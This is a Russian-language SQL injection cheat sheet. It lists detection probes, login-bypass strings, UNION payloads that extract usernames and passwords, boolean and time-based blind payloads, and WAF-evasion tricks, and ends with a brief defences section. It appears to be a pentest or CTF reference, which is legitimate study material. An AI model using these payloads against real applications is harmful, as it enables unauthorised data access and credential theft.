# SQL Injection — Шпаргалка

## Обнаружение

| Признак | Что пробовать |
|---------|---------------|
| Ошибки SQL | `'`, `"`, `\`, `';`, `--` |
| Boolean-поведение | `' OR 1=1--` vs `' OR 1=2--` |
| Задержка по времени | `' OR SLEEP(5)--` / `pg_sleep(5)` |
| UNION | `' UNION SELECT NULL--` (увеличивать число колонок) |

## Основные payload'ы

### Обход аутентификации
```sql
' OR 1=1--
' OR '1'='1
admin'--
' OR 1=1#
```

### UNION-based
```sql
' UNION SELECT NULL--
' UNION SELECT NULL,NULL--
' UNION SELECT username,password FROM users--
' UNION SELECT sql FROM sqlite_master--          -- схема SQLite
' UNION SELECT table_name FROM information_schema.tables--
```

### Blind / Boolean
```sql
' AND 1=1--
' AND 1=2--
' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='admin')='a'--
```

### Time-based Blind
```sql
' OR IF(1=1,SLEEP(5),0)--          -- MySQL
'; SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END--  -- PostgreSQL
```

### Комментарии
```
--          (большинство СУБД)
#           (MySQL)
/* comment */
```

## Советы

- Сначала определи **количество колонок** (`ORDER BY` или `UNION SELECT NULL...`)
- В UNION типы данных должны совпадать
- Пробуй и **строковый**, и **числовой** контекст
- Обход WAF: разный регистр, комментарии внутри ключевых слов (`UN/**/ION`), double encoding

## Защита

- Параметризованные запросы / prepared statements
- ORM с корректным биндингом
- Учётка БД с минимальными правами
- Валидация ввода — только как дополнительный слой
